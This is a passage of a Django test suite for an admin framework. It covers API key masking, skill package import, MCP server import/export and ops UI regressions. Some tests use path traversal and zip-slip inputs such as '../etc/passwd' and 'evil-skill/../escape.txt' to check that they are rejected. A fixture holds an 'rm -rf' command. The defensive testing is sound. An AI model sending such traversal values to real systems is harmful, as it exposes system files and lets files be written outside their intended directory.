        self.assertEqual(target.max_tokens, 4096)

    def test_ai_config_list_never_exposes_plaintext_api_key(self):
        from django_layuix.ai.models import AIModelConfig

        secret = 'sk-very-secret-1234567890'
        AIModelConfig.objects.create(
            name='secret-config', provider='custom', model='model-x',
            api_key=secret,
        )
        admin = self._create_admin('ai-list-admin')
        force_login_with_token(self.client, admin)

        response = self.client.get('/admin/api/ai/config/list/')
        self.assertEqual(response.status_code, 200)
        self.assertNotIn(secret, response.content.decode('utf-8'))
        rows = response.json()['data']['list']
        self.assertEqual(len(rows), 1)
        self.assertNotIn('api_key', rows[0])
        self.assertTrue(rows[0]['api_key_masked'].endswith(secret[-4:]))

    def test_plugin_metadata_reports_missing_pip_dependency_once(self):
        from django_layuix.rbac import plugins as plugin_module

        manager = mock.Mock()
        manager.filter.return_value.first.return_value = None
        with mock.patch.object(plugin_module, '_db', return_value=manager), \
                mock.patch.object(plugin_module, '_satisfies', return_value=False):
            errors = plugin_module.validate_plugin_metadata({
                'name': 'demo-plugin',
                'dependencies': ['definitely-not-installed-package'],
            })
        self.assertEqual(len(errors), 1)
        self.assertIn('缺少依赖', errors[0])

    def test_frontend_static_sources_keep_final_hardening_fixes(self):
        package = Path(__file__).resolve().parents[1]
        pages = package / 'static' / 'layui' / 'pages'

        index = (package / 'templates' / 'admin' / 'index.html').read_text(
            encoding='utf-8'
        )
        self.assertIn("$('<img>').attr({", index)
        self.assertIn("var hashIndex = url.indexOf('#')", index)
        self.assertIn('parentMenuUrl', index)

        capabilities = (pages / 'ai-capabilities.html').read_text(encoding='utf-8')
        # 三个独立模板均显式提交 is_active，写法随 UI 改造调整，按关键点宽松校验。
        self.assertIn('is_active', capabilities)
        self.assertIn("':checked'", capabilities)

        automation = (pages / 'ops-automation.html').read_text(encoding='utf-8')
        self.assertNotIn('setTimeout(', automation)
        # 批量执行的服务器勾选校验已迁入统一工作台。
        server_page = (pages / 'server.html').read_text(encoding='utf-8')
        self.assertIn("$('.batch-srv:checked')", server_page)
        self.assertIn('请选择服务器', server_page)

        dependencies = (pages / 'plugin-dependencies.html').read_text(encoding='utf-8')
        self.assertIn('getToken()', dependencies)
        self.assertIn('getApi(', dependencies)
        self.assertIn('handleApiUnauthorized', dependencies)

        config = (pages / 'config.html').read_text(encoding='utf-8')
        self.assertIn('window.parent.document.title', config)

        monitor = (pages / 'monitor.html').read_text(encoding='utf-8')
        self.assertNotIn('layer.msg(esc(', monitor)
        self.assertNotIn('+ esc(res.data', monitor)

        # 缓存版本号跟随包版本，避免版本升级后测试断言过期。
        version_match = re.search(
            r"__version__\s*=\s*'([^']+)'",
            (package / '__init__.py').read_text(encoding='utf-8'),
        )
        self.assertIsNotNone(version_match)
        for name in ('server.html', 'permission.html'):
            source = (pages / name).read_text(encoding='utf-8')
            self.assertIn(
                'data-admin.css?v=%s' % version_match.group(1), source
            )

        ops_views_source = (package / 'ops' / 'views.py').read_text(encoding='utf-8')
        self.assertIn('from .server_views import', ops_views_source)
        self.assertIn('from .security import', ops_views_source)
        self.assertLess(len(ops_views_source.splitlines()), 120)

    def test_sidebar_groups_start_collapsed_and_home_tab_matches_menu(self):
        package = Path(__file__).resolve().parents[1]
        index = (package / 'templates' / 'admin' / 'index.html').read_text(
            encoding='utf-8'
        )
        sidebar = (package / 'templatetags' / 'sidebar_menu.py').read_text(
            encoding='utf-8'
        )
        i18n = (package / 'static' / 'layui' / 'js' / 'i18n.js').read_text(
            encoding='utf-8'
        )
        base = (package / 'templates' / 'admin' / 'base.html').read_text(
            encoding='utf-8'
        )
        self.assertIn('class="menu-group-title collapsed"', index)
        self.assertIn('aria-expanded="false"', index)
        self.assertIn('<div class="sub-menu" id=', index)
        self.assertIn("attr('aria-expanded', 'false')", index)
        self.assertIn('div class="menu-group-title collapsed"', sidebar)
        self.assertIn('div class="sub-menu"', sidebar)
        self.assertIn("title.classList.add('collapsed')", base)
        self.assertIn("'header.home': '仪表盘'", i18n)
        self.assertIn("'header.home': 'Dashboard'", i18n)


class OpsWorkbenchToolbarTests(TestCase):
    """统一运维工作台工具栏回归。"""

    def test_add_server_button_is_bound_and_shortcuts_removed(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'server.html').read_text(encoding='utf-8')
        self.assertIn('id="addServerBtn"', source)
        self.assertIn(
            "$('#addServerBtn').on('click', function () { openServerForm(null); });",
            source,
        )
        self.assertNotIn('id="batchExecBtn"', source)
        self.assertNotIn('id="automationBtn"', source)


class SkillPackageCompatibilityTests(TestCase):
    """官方 SKILL.md / ZIP 技能包导入、查看、编辑、删除回归。"""

    SKILL_MD = """---
name: demo-skill
description: 演示官方技能包
license: MIT
compatibility: Python 3.10+
metadata:
  category: 运维
  version: "1.2.0"
  author: 影子（Yingzi）
allowed-tools: Read, Grep, Bash
---

# Demo Skill
技能正文
"""

    def setUp(self):
        from django_layuix.ai.models import SkillDefinition

        self.skill_model = SkillDefinition
        role = Role.objects.create(name='AI技能测试角色', code='ai-skill-test')
        for code in ('ai_config:view', 'ai_config:add',
                     'ai_config:edit', 'ai_config:delete'):
            menu = Menu.objects.create(name=code, permission=code, menu_type=2)
            role.menus.add(menu)
        self.user = get_user_model().objects.create_user(
            username='skill-tester', password='pass12345'
        )
        self.user.roles.add(role)
        force_login_with_token(self.client, self.user)

    def _zip_bytes(self, files):
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, 'w', zipfile.ZIP_DEFLATED) as archive:
            for path, content in files.items():
                data = content if isinstance(content, bytes) else content.encode('utf-8')
                archive.writestr(path, data)
        return buffer.getvalue()

    def _import_zip(self, files):
        return self.client.post('/admin/api/ai/skills/import/', {
            'file': SimpleUploadedFile(
                'skill.zip', self._zip_bytes(files), content_type='application/zip'
            ),
        })

    def test_valid_zip_import_and_package_file_lookup(self):
        response = self._import_zip({
            'demo-skill/SKILL.md': self.SKILL_MD,
            'demo-skill/scripts/run.sh': '#!/bin/sh\necho demo\n',
            'demo-skill/assets/logo.bin': b'\x00\xff\x10',
        })
        self.assertEqual(response.status_code, 200, response.content)
        payload = response.json()
        self.assertEqual(payload['code'], 200)
        self.assertTrue(payload['data']['created'])
        self.assertEqual(payload['data']['source'], 'zip')
        self.assertEqual(payload['data']['file_count'], 3)

        skill = self.skill_model.objects.get(pk=payload['data']['id'])
        self.assertEqual(skill.code, 'demo-skill')
        self.assertEqual(skill.description, '演示官方技能包')
        self.assertIn('# Demo Skill', skill.prompt)
        self.assertEqual(skill.license, 'MIT')
        self.assertEqual(skill.compatibility, 'Python 3.10+')
        self.assertEqual(skill.allowed_tools, 'Read, Grep, Bash')
        self.assertEqual(skill.metadata_json['category'], '运维')
        self.assertEqual(skill.config['version'], '1.2.0')
        self.assertEqual(skill.source, 'zip')
        self.assertIn('scripts/run.sh', skill.package_files)
        binary = skill.package_files['assets/logo.bin']
        self.assertEqual(binary['encoding'], 'base64')
        self.assertEqual(base64.b64decode(binary['content']), b'\x00\xff\x10')

        file_url = '/admin/api/ai/skills/%s/file/' % skill.id
        for path, fragment in (
            ('SKILL.md', '技能正文'),
            ('demo-skill/SKILL.md', '技能正文'),
            ('scripts/run.sh', 'echo demo'),
        ):
            with self.subTest(path=path):
                detail = self.client.get(file_url, {'path': path})
                self.assertEqual(detail.status_code, 200, detail.content)
                self.assertIn(fragment, detail.json()['content'])
        binary_detail = self.client.get(file_url, {'path': 'assets/logo.bin'})
        self.assertEqual(binary_detail.status_code, 200)
        self.assertEqual(binary_detail.json()['encoding'], 'base64')

        for path in ('../etc/passwd', 'scripts/../SKILL.md', '/etc/passwd', '..\\secret'):
            with self.subTest(path=path):
                blocked = self.client.get(file_url, {'path': path})
                self.assertEqual(blocked.status_code, 404)

        listing = self.client.get('/admin/api/ai/skills/?page=1&page_size=10')
        self.assertEqual(listing.status_code, 200)
        row = next(
            item for item in listing.json()['data']['list']
            if item['id'] == skill.id
        )
        self.assertEqual(row['source'], 'zip')
        self.assertEqual(row['file_count'], 3)
        self.assertEqual(row['metadata']['author'], '影子（Yingzi）')
        self.assertEqual(row['allowed_tools'], 'Read, Grep, Bash')

    def test_zip_import_updates_existing_skill_then_manual_save_and_delete(self):
        existing = self.skill_model.objects.create(
            code='demo-skill', name='旧技能', description='旧描述', prompt='旧正文'
        )
        response = self._import_zip({'demo-skill/SKILL.md': self.SKILL_MD})
        self.assertEqual(response.status_code, 200, response.content)
        payload = response.json()['data']
        self.assertFalse(payload['created'])
        self.assertEqual(payload['id'], existing.id)
        existing.refresh_from_db()
        self.assertEqual(existing.description, '演示官方技能包')
        self.assertEqual(existing.source, 'zip')

        manual_payload = {
            'id': existing.id,
            'name': '手工技能',
            'code': 'manual-skill',
            'description': '手工编辑技能',
            'prompt': '# 手工正文',
            'license': 'Apache-2.0',
            'compatibility': 'Django 5.2',
            'metadata_json': {'owner': 'ops'},
            'allowed_tools': 'Bash',
            'config': {'category': '手工'},
            'sort': 3,
        }
        saved = self.client.post(
            '/admin/api/ai/skills/save/',
            json.dumps(manual_payload),
            content_type='application/json',
        )
        self.assertEqual(saved.status_code, 200, saved.content)
        existing.refresh_from_db()
        self.assertEqual(existing.code, 'manual-skill')
        self.assertEqual(existing.license, 'Apache-2.0')
        self.assertEqual(existing.metadata_json, {'owner': 'ops'})
        self.assertEqual(existing.allowed_tools, 'Bash')
        # 编辑已导入技能保留真实来源，避免把 zip 历史抹成 manual。
        self.assertEqual(existing.source, 'zip')

        removed = self.client.delete(
            '/admin/api/ai/skills/%s/delete/' % existing.id
        )
        self.assertEqual(removed.status_code, 200, removed.content)
        self.assertFalse(self.skill_model.objects.filter(pk=existing.id).exists())

    def test_invalid_skill_packages_are_rejected(self):
        cases = [
            (
                'missing-description',
                {'bad-skill/SKILL.md': '---\nname: bad-skill\n---\n正文\n'},
                'description',
            ),
            (
                'uppercase-name',
                {'Bad-Skill/SKILL.md': '---\nname: Bad-Skill\ndescription: 测试\n---\n正文\n'},
                'name',
            ),
            (
                'duplicate-key',
                {'dup-skill/SKILL.md': '---\nname: dup-skill\nname: dup-skill\ndescription: 测试\n---\n正文\n'},
                '重复键',
            ),
            (
                'directory-mismatch',
                {'other-dir/SKILL.md': self.SKILL_MD},
                '目录名',
            ),
            (
                'zip-slip',
                {
                    'evil-skill/SKILL.md': '---\nname: evil-skill\ndescription: 测试\n---\n正文\n',
                    'evil-skill/../escape.txt': 'bad',
                },
                '非法路径',
            ),
            (
                'missing-skill-md',
                {'empty-skill/readme.txt': 'no frontmatter here'},
                'SKILL.md',
            ),
        ]
        initial_count = self.skill_model.objects.count()
        for label, files, fragment in cases:
            with self.subTest(case=label):
                response = self._import_zip(files)
                self.assertEqual(response.status_code, 400, response.content)
                self.assertIn(fragment, response.json()['msg'])
        self.assertEqual(self.skill_model.objects.count(), initial_count)

    def test_skill_import_and_file_lookup_require_permissions(self):
        limited = get_user_model().objects.create_user(
            username='skill-limited', password='pass12345'
        )
        client = Client()
        force_login_with_token(client, limited)

        blocked_import = client.post('/admin/api/ai/skills/import/', {
            'file': SimpleUploadedFile(
                'skill.zip', self._zip_bytes({'demo-skill/SKILL.md': self.SKILL_MD}),
                content_type='application/zip',
            ),
        })
        self.assertEqual(blocked_import.status_code, 403)

        skill = self.skill_model.objects.create(
            code='demo-skill', name='演示技能', description='演示',
            package_files={'SKILL.md': {'content': '正文', 'encoding': 'text', 'size': 4}},
        )
        blocked_file = client.get(
            '/admin/api/ai/skills/%s/file/' % skill.id, {'path': 'SKILL.md'}
        )
        self.assertEqual(blocked_file.status_code, 403)

    def test_ai_page_exposes_zip_import_and_official_fields(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'ai-capabilities.html').read_text(encoding='utf-8')
        for token in (
            'id="skillImportBtn"',
            'id="skillImportInput"',
            'accept=".zip"',
            '/admin/api/ai/skills/import/',
            '/file/?path=',
            'name="allowed-tools"',
            'name="metadata"',
            'name="license"',
            'name="compatibility"',
        ):
            with self.subTest(token=token):
                self.assertIn(token, source)


class SkillMcpMarketTests(TestCase):
    """Skill/MCP 市场化字段、导入导出与文件管理回归。"""

    SKILL_MD = """---
name: market-demo
description: 市场字段验证技能
license: MIT
metadata:
  category: 数据分析
  version: "3.0.0"
  tags: "报表, SQL"
---

# Market Demo
市场正文
"""

    def setUp(self):
        from django_layuix.ai.models import MCPServer, SkillDefinition

        self.skill_model = SkillDefinition
        self.mcp_model = MCPServer
        role = Role.objects.create(name='AI市场测试角色', code='ai-market-test')
        for code in ('ai_config:view', 'ai_config:add',
                     'ai_config:edit', 'ai_config:delete'):
            menu = Menu.objects.create(name=code, permission=code, menu_type=2)
            role.menus.add(menu)
        self.user = get_user_model().objects.create_user(
            username='market-tester', password='pass12345'
        )
        self.user.roles.add(role)
        force_login_with_token(self.client, self.user)

    def _zip_bytes(self, files):
        buffer = io.BytesIO()
        with zipfile.ZipFile(buffer, 'w', zipfile.ZIP_DEFLATED) as archive:
            for path, content in files.items():
                data = content if isinstance(content, bytes) else content.encode('utf-8')
                archive.writestr(path, data)
        return buffer.getvalue()

    def test_skill_manual_fields_and_filters(self):
        payload = {
            'name': '分类技能', 'code': 'category-skill', 'description': '独立字段验证',
            'category': '开发工具', 'version': '2.1.0', 'tags': ['api', '自动化'],
            'prompt': '# 正文', 'config': {}, 'metadata_json': {},
            'allowed_tools': 'Bash', 'is_active': True,
        }
        saved = self.client.post(
            '/admin/api/ai/skills/save/',
            json.dumps(payload), content_type='application/json',
        )
        self.assertEqual(saved.status_code, 200, saved.content)
        skill = self.skill_model.objects.get(pk=saved.json()['data']['id'])
        self.assertEqual(skill.category, '开发工具')
        self.assertEqual(skill.version, '2.1.0')
        self.assertEqual(skill.tags, ['api', '自动化'])
        self.assertEqual(skill.creator, 'market-tester')
        self.assertEqual(skill.source, 'manual')

        listing = self.client.get('/admin/api/ai/skills/', {
            'page': 1, 'page_size': 10, 'category': '开发工具', 'keyword': '自动化',
        })
        self.assertEqual(listing.status_code, 200)
        rows = listing.json()['data']['list']
        self.assertEqual(len(rows), 1)
        self.assertEqual(rows[0]['version'], '2.1.0')
        self.assertEqual(rows[0]['tags'], ['api', '自动化'])
        self.assertEqual(rows[0]['creator'], 'market-tester')
        self.assertTrue(rows[0]['create_time'])

        empty = self.client.get('/admin/api/ai/skills/', {
            'page': 1, 'page_size': 10, 'category': '不存在的分类',
        })
        self.assertEqual(empty.json()['data']['total'], 0)

    def test_skill_edit_preserves_imported_source(self):
        skill = self.skill_model.objects.create(
            name='导入技能', code='imported-skill', description='导入原始描述',
            prompt='# 正文', source='zip', creator='importer',
            package_files={'imported-skill/SKILL.md': {'content': '# 正文', 'encoding': 'text'}},
        )
        saved = self.client.post(
            '/admin/api/ai/skills/save/',
            json.dumps({
                'id': skill.pk, 'name': skill.name, 'code': skill.code,
                'description': '编辑后的描述', 'prompt': skill.prompt,
            }),
            content_type='application/json',
        )
        self.assertEqual(saved.status_code, 200, saved.content)
        skill.refresh_from_db()
        self.assertEqual(skill.source, 'zip')
        self.assertEqual(skill.description, '编辑后的描述')
        self.assertEqual(skill.creator, 'importer')
        self.assertIn('imported-skill/SKILL.md', skill.package_files)

        legacy = self.skill_model.objects.create(
            name='历史技能', code='legacy-skill', description='历史描述', source=''
        )
        legacy_saved = self.client.post(
            '/admin/api/ai/skills/save/',
            json.dumps({
                'id': legacy.pk, 'name': legacy.name, 'code': legacy.code,
                'description': '历史描述已更新',
            }),
            content_type='application/json',
        )
        self.assertEqual(legacy_saved.status_code, 200, legacy_saved.content)
        legacy.refresh_from_db()
        self.assertEqual(legacy.source, 'manual')

    def test_skill_save_generates_standard_skill_md_and_validates_bundle(self):
        from django_layuix.ai.views import _parse_skill_markdown

        payload = {
            'name': '标准技能', 'code': 'standard-skill',
            'description': '验证标准模板生成', 'prompt': '# 正文\n按步骤执行。',
            'license': 'MIT', 'compatibility': 'Django 5.2',
            'metadata_json': {'owner': 'ops'},
            'allowed_tools': 'Read Grep Bash',
            'package_files': {
                'scripts/demo.py': {'content': 'print(1)', 'encoding': 'text'},
            },
        }
        saved = self.client.post(
            '/admin/api/ai/skills/save/',
            json.dumps(payload), content_type='application/json',
        )
        self.assertEqual(saved.status_code, 200, saved.content)
        skill = self.skill_model.objects.get(pk=saved.json()['data']['id'])
        self.assertIn('SKILL.md', skill.package_files)
        self.assertIn('scripts/demo.py', skill.package_files)
        parsed = _parse_skill_markdown(skill.package_files['SKILL.md']['content'])
        self.assertEqual(parsed['name'], 'standard-skill')
        self.assertEqual(parsed['description'], '验证标准模板生成')
        self.assertEqual(parsed['license'], 'MIT')
        self.assertEqual(parsed['metadata'], {'owner': 'ops'})
        self.assertEqual(parsed['allowed_tools'], 'Read Grep Bash')
        self.assertIn('按步骤执行。', parsed['body'])

        bundle_response = self.client.get(
            '/admin/api/ai/skills/%s/bundle/' % skill.pk
        )
        self.assertEqual(bundle_response.status_code, 200, bundle_response.content)
        bundle_files = bundle_response.json()['data']['files']
        self.assertIn('scripts/demo.py', bundle_files)
        self.assertNotIn('SKILL.md', bundle_files)

        invalid = self.client.post(
            '/admin/api/ai/skills/save/',
            json.dumps({
                'name': '非法路径', 'code': 'bad-path-skill',
                'description': '路径穿越应被拒绝', 'prompt': '# 正文',
                'package_files': {'../evil.txt': {'content': 'x', 'encoding': 'text'}},
            }),
            content_type='application/json',
        )
        self.assertEqual(invalid.status_code, 400, invalid.content)
        self.assertFalse(self.skill_model.objects.filter(code='bad-path-skill').exists())

    def test_skill_bundle_removal_requires_delete_permission(self):
        skill = self.skill_model.objects.create(
            name='权限技能', code='permission-skill', description='权限验证',
            prompt='# 正文',
            package_files={'scripts/keep.py': {'content': 'print(1)', 'encoding': 'text', 'size': 8}},
        )
        edit_role = Role.objects.create(name='AI仅编辑角色', code='ai-edit-only')
        for code in ('ai_config:view', 'ai_config:add', 'ai_config:edit'):
            menu = Menu.objects.create(name=code + '-edit-only', permission=code, menu_type=2)
            edit_role.menus.add(menu)
        editor = get_user_model().objects.create_user(
            username='skill-editor', password='pass12345'
        )
        editor.roles.add(edit_role)
        force_login_with_token(self.client, editor)

        response = self.client.post(
            '/admin/api/ai/skills/save/',
            json.dumps({
                'id': skill.pk, 'name': skill.name, 'code': skill.code,
                'description': skill.description, 'prompt': skill.prompt,
                'package_files': {},
            }),
            content_type='application/json',
        )
        self.assertEqual(response.status_code, 403, response.content)
        skill.refresh_from_db()
        self.assertIn('scripts/keep.py', skill.package_files)

    def test_skill_url_import_sets_market_fields(self):
        package = io.BytesIO(self._zip_bytes({
            'market-demo/SKILL.md': self.SKILL_MD,
        }))
        with mock.patch(
            'django_layuix.ai.views._fetch_skill_package_url', return_value=package
        ) as fetch:
            response = self.client.post(
                '/admin/api/ai/skills/import/',
                json.dumps({'url': 'https://example.com/market-demo.zip'}),
                content_type='application/json',
            )
        self.assertEqual(response.status_code, 200, response.content)
        fetch.assert_called_once_with('https://example.com/market-demo.zip')
        skill = self.skill_model.objects.get(pk=response.json()['data']['id'])
        self.assertEqual(skill.source, 'url')
        self.assertEqual(skill.category, '数据分析')
        self.assertEqual(skill.version, '3.0.0')
        self.assertEqual(skill.tags, ['报表', 'SQL'])
        self.assertEqual(skill.creator, 'market-tester')

    def test_skill_directory_import_and_file_management(self):
        files = [
            SimpleUploadedFile('SKILL.md', self.SKILL_MD.encode('utf-8')),
            SimpleUploadedFile('run.sh', b'#!/bin/sh\necho ok\n'),
        ]
        response = self.client.post('/admin/api/ai/skills/import-directory/', {
            'files': files,
            'paths': ['market-demo/SKILL.md', 'market-demo/scripts/run.sh'],
        })
        self.assertEqual(response.status_code, 200, response.content)
        skill = self.skill_model.objects.get(pk=response.json()['data']['id'])
        self.assertEqual(skill.source, 'directory')
        self.assertEqual(skill.category, '数据分析')
        self.assertIn('scripts/run.sh', skill.package_files)

        manage_url = '/admin/api/ai/skills/%s/file/manage/' % skill.id
        added = self.client.post(manage_url, json.dumps({
            'path': 'docs/guide.md', 'content': '使用指南', 'encoding': 'text',
        }), content_type='application/json')
        self.assertEqual(added.status_code, 200, added.content)
        detail = self.client.get(
            '/admin/api/ai/skills/%s/file/' % skill.id, {'path': 'docs/guide.md'}
        )
        self.assertEqual(detail.status_code, 200)
        self.assertEqual(detail.json()['content'], '使用指南')

        unsafe = self.client.post(manage_url, json.dumps({
            'path': '../escape.md', 'content': 'bad', 'encoding': 'text',
        }), content_type='application/json')
        self.assertEqual(unsafe.status_code, 400)

        removed = self.client.delete(
            manage_url, json.dumps({'path': 'docs/guide.md'}),
            content_type='application/json',
        )
        self.assertEqual(removed.status_code, 200, removed.content)
        self.assertEqual(self.client.get(
            '/admin/api/ai/skills/%s/file/' % skill.id, {'path': 'docs/guide.md'}
        ).status_code, 404)

    def test_mcp_market_fields_export_template_and_import(self):
        payload = {
            'name': '文件系统 MCP', 'code': 'filesystem-mcp', 'description': '文件能力',
            'category': '开发工具', 'type': '官方', 'cover': '📁',
            'tools': ['read_file', 'write_file'], 'transport': 'stdio',
            'command': 'npx filesystem /data', 'url': '', 'timeout': 30,
            'headers': {'Authorization': 'Bearer secret'}, 'env': {'TOKEN': 'secret'},
            'is_active': True,
        }
        saved = self.client.post(
            '/admin/api/ai/mcp-servers/save/',
            json.dumps(payload), content_type='application/json',
        )
        self.assertEqual(saved.status_code, 200, saved.content)
        server = self.mcp_model.objects.get(pk=saved.json()['data']['id'])
        self.assertEqual(server.category, '开发工具')
        self.assertEqual(server.type, '官方')
        self.assertEqual(server.cover, '📁')
        self.assertEqual(server.tools, ['read_file', 'write_file'])

        listing = self.client.get('/admin/api/ai/mcp-servers/', {
            'page': 1, 'page_size': 10, 'category': '开发工具', 'type': '官方',
        })
        row = listing.json()['data']['list'][0]
        self.assertEqual(row['tool_count'], 2)
        self.assertEqual(row['cover'], '📁')

        exported = self.client.get('/admin/api/ai/mcp-servers/export/')
        self.assertEqual(exported.status_code, 200)
        self.assertNotIn('Bearer secret', exported.content.decode())
        self.assertNotIn('"TOKEN"', exported.content.decode())
        self.assertTrue(exported.json()['data']['list'][0]['headers_set'])

        template = self.client.get('/admin/api/ai/mcp-servers/template/')
        self.assertEqual(template.status_code, 200)
        self.assertTrue(template.json()['data']['list'])

        imported = self.client.post('/admin/api/ai/mcp-servers/import/', json.dumps({
            'list': [{
                'name': '数据库 MCP', 'code': 'database-mcp',
                'category': '数据服务', 'type': '社区', 'cover': '🗄',
                'tools': [{'name': 'query'}], 'transport': 'stdio',
                'command': 'npx db-mcp', 'timeout': 20, 'is_active': False,
            }],
        }), content_type='application/json')
        self.assertEqual(imported.status_code, 200, imported.content)
        self.assertEqual(imported.json()['data']['total'], 1)
        database = self.mcp_model.objects.get(code='database-mcp')
        self.assertEqual(database.category, '数据服务')
        self.assertEqual(database.tools, [{'name': 'query'}])

    def test_new_import_export_endpoints_require_permissions(self):
        limited = get_user_model().objects.create_user(
            username='market-limited', password='pass12345'
        )
        client = Client()
        force_login_with_token(client, limited)

        self.assertEqual(client.post('/admin/api/ai/skills/import-directory/', {}).status_code, 403)
        self.assertEqual(client.get('/admin/api/ai/mcp-servers/export/').status_code, 403)
        self.assertEqual(client.post('/admin/api/ai/mcp-servers/import/', {}).status_code, 403)

        skill = self.skill_model.objects.create(
            code='market-demo', name='演示技能', description='演示'
        )
        manage_url = '/admin/api/ai/skills/%s/file/manage/' % skill.id
        self.assertEqual(client.post(manage_url, json.dumps({
            'path': 'SKILL.md', 'content': 'x',
        }), content_type='application/json').status_code, 403)

    def test_ai_page_exposes_market_fields_and_actions(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'ai-capabilities.html').read_text(encoding='utf-8')
        for token in (
            'id="skillUrlImportBtn"', 'id="skillDirImportBtn"',
            'id="mcpExportBtn"', 'id="mcpTemplateBtn"',
            '/admin/api/ai/skills/import-directory/',
            '/admin/api/ai/mcp-servers/export/',
            '/admin/api/ai/mcp-servers/template/',
            '/admin/api/ai/mcp-servers/import/',
            '/file/manage/',
            'name="category"', 'name="version"', 'name="tags"',
            'name="tools"', 'name="cover"', 'id="mcpType"',
        ):
            with self.subTest(token=token):
                self.assertIn(token, source)


class DashboardRealtimeTests(SimpleTestCase):
    """首页系统监控实时刷新启动时序回归。"""

    def test_realtime_start_runs_after_handler_is_defined(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'dashboard.html').read_text(encoding='utf-8')
        definition = source.find('window.__dashboardStartRealtime = function')
        startup = source.find(
            "if (modeKnown && typeof window.__dashboardStartRealtime === 'function')"
        )
        self.assertNotEqual(definition, -1)
        self.assertNotEqual(startup, -1)
        self.assertGreater(startup, definition)
        self.assertIn('if (realtimeStarted) return;', source)
        self.assertIn('/admin/api/rbac/system/info/stream-ticket/', source)
        self.assertIn("new EventSource(streamUrl)", source)
        self.assertIn('stream_ticket=', source)
        self.assertNotIn('layui_sse_failed', source)
        self.assertIn('setInterval(function()', source)


class OpsBatchResultTableTests(SimpleTestCase):
    """批量执行单行表单与结果列表契约回归。"""

    def test_batch_form_uses_single_row_and_result_table(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix' / 'static' / 'layui' / 'pages'
                  / 'server.html').read_text(encoding='utf-8')
        for token in (
            'class="layui-form ops-form-grid ops-batch-form"',
            '.ops-batch-form { display: flex; flex-wrap: wrap;',
            'class="layui-form-item ops-batch-target"',
            'id="serverPickerInput"',
            'class="ops-server-picker"',
            'class="layui-form-item ops-batch-timeout"',
            'class="layui-form-item ops-batch-command"',
            'class="layui-form-item ops-batch-action"',
            'id="runBatchBtn"',
            'data-permission="server:terminal"',
            "!window.LayuiUI.hasPerm('server:terminal')",
            'id="batchResultTable"',
            'lay-filter="batchResultTable"',
            "table.on('tool(batchResultTable)'",
            'function openBatchResultDetail',
            'LayuiUI.detailDialog({',
            "postApi('/admin/api/ops/batch-exec/'",
            "$('.batch-srv:checked')",
        ):
            with self.subTest(token=token):
                self.assertIn(token, source)
        self.assertNotIn('<pre class="result" id="batchResult">', source)
        self.assertNotIn(
            '.ops-batch-form .ops-batch-action .layui-btn { min-width:', source
        )

    def test_server_picker_searches_remote_servers(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/server.html').read_text(
            encoding='utf-8'
        )
        i18n = (root / 'django_layuix/static/layui/js/i18n.js').read_text(
            encoding='utf-8'
        )
        for token in (
            "'/admin/api/ops/servers/?page=1&page_size=100'",
            "'&keyword='",
            'function refreshServerList(keyword)',
            'setTimeout(function(){ refreshServerList(keyword); }, 200)',
            'selectedServers.has(id)',
            'serverSearchSeq',
            'class="ops-server-picker__input control-exempt"',
            "I18N.trSource('未选择服务器')",
            "I18N.trSource('未找到服务器')",
            "I18N.trSource('搜索中...')",
            '.ops-server-picker.is-open .ops-empty-hint,',
            '.ops-server-picker__control:focus-within .ops-empty-hint { display: none; }',
        ):
            with self.subTest(token=token):
                self.assertIn(token, source)
        self.assertNotIn('selectedServerIds', source)
        for source_text in ('未选择服务器', '未找到服务器', '搜索中...'):
            self.assertIn('"%s"' % source_text, i18n)

    def test_server_password_fields_support_visibility_toggle(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/server.html').read_text(
            encoding='utf-8'
        )
        common_js = (root / 'django_layuix/static/layui/js/common.js').read_text(
            encoding='utf-8'
        )
        for token in (
            'data-password-toggle="#serverPassword"',
            'data-password-toggle="#credPassword"',
            'LayuiUI.passwordToggles(layero[0])',
            'class="ops-password-toggle"',
        ):
            with self.subTest(token=token):
                self.assertIn(token, source)
        self.assertIn('function enablePasswordToggles(root)', common_js)
        self.assertIn('passwordToggles: enablePasswordToggles', common_js)

    def test_server_test_connection_moves_to_row_actions(self):
        root = Path(__file__).resolve().parents[2]
        source = (root / 'django_layuix/static/layui/pages/server.html').read_text(
            encoding='utf-8'
        )
        for token in (
            "event: 'test', label: t('server.testConnect')",
            '{{- LayuiUI.rowActions(actions) }}',
            "obj.event === 'test'",
            'data.index === 2 && typeof refreshServerList',
        ):
            with self.subTest(token=token):
                self.assertIn(token, source)
        self.assertNotIn('id="testConnectBtn"', source)
        self.assertNotIn('afterSave', source)
        self.assertNotIn('primaryCount', source)
        self.assertNotIn('iconOnly', source)


class OpsListFilterTests(TestCase):
    """审计、定时任务、凭据列表筛选接口回归。"""

    def setUp(self):
        from django_layuix.ops.models import (
            Credential, ScheduledCommand, SshOperationLog,
        )

        self.admin = get_user_model().objects.create_superuser(
            username='ops_filter_admin', email='ops-filter@example.com',
            password='pass12345'
        )
        force_login_with_token(self.client, self.admin)

        self.key_cred = Credential.objects.create(
            name='生产部署密钥', code='prod-deploy-key', cred_type='key',
            description='生产环境部署', is_active=True
        )
        self.pwd_cred = Credential.objects.create(
            name='临时测试密码', code='temp-test-pwd', cred_type='password',
            description='临时验证', is_active=False
        )
        self.sched_job = ScheduledCommand.objects.create(
            name='生成日报', code='daily-report', cron_expression='0 9 * * *',
            command='python report.py', description='每天生成报表', is_active=True
        )
        self.sched_disabled = ScheduledCommand.objects.create(
            name='清理缓存', code='clear-cache', cron_expression='0 3 * * *',
            command='rm -rf /tmp/cache', description='夜间清理', is_active=False
        )
        SshOperationLog.objects.create(
            user=self.admin, server_snapshot='web-01:22', command='uptime',
            output_excerpt='up 10 days', success=True, batch_id='batch-ok'
        )
        SshOperationLog.objects.create(
            user=self.admin, server_snapshot='db-02:22', command='check disk',
            output_excerpt='no space', success=False, batch_id='batch-fail'
        )

    def test_audit_keyword_and_success_filters(self):
        response = self.client.get('/admin/api/ops/ssh-logs/', {
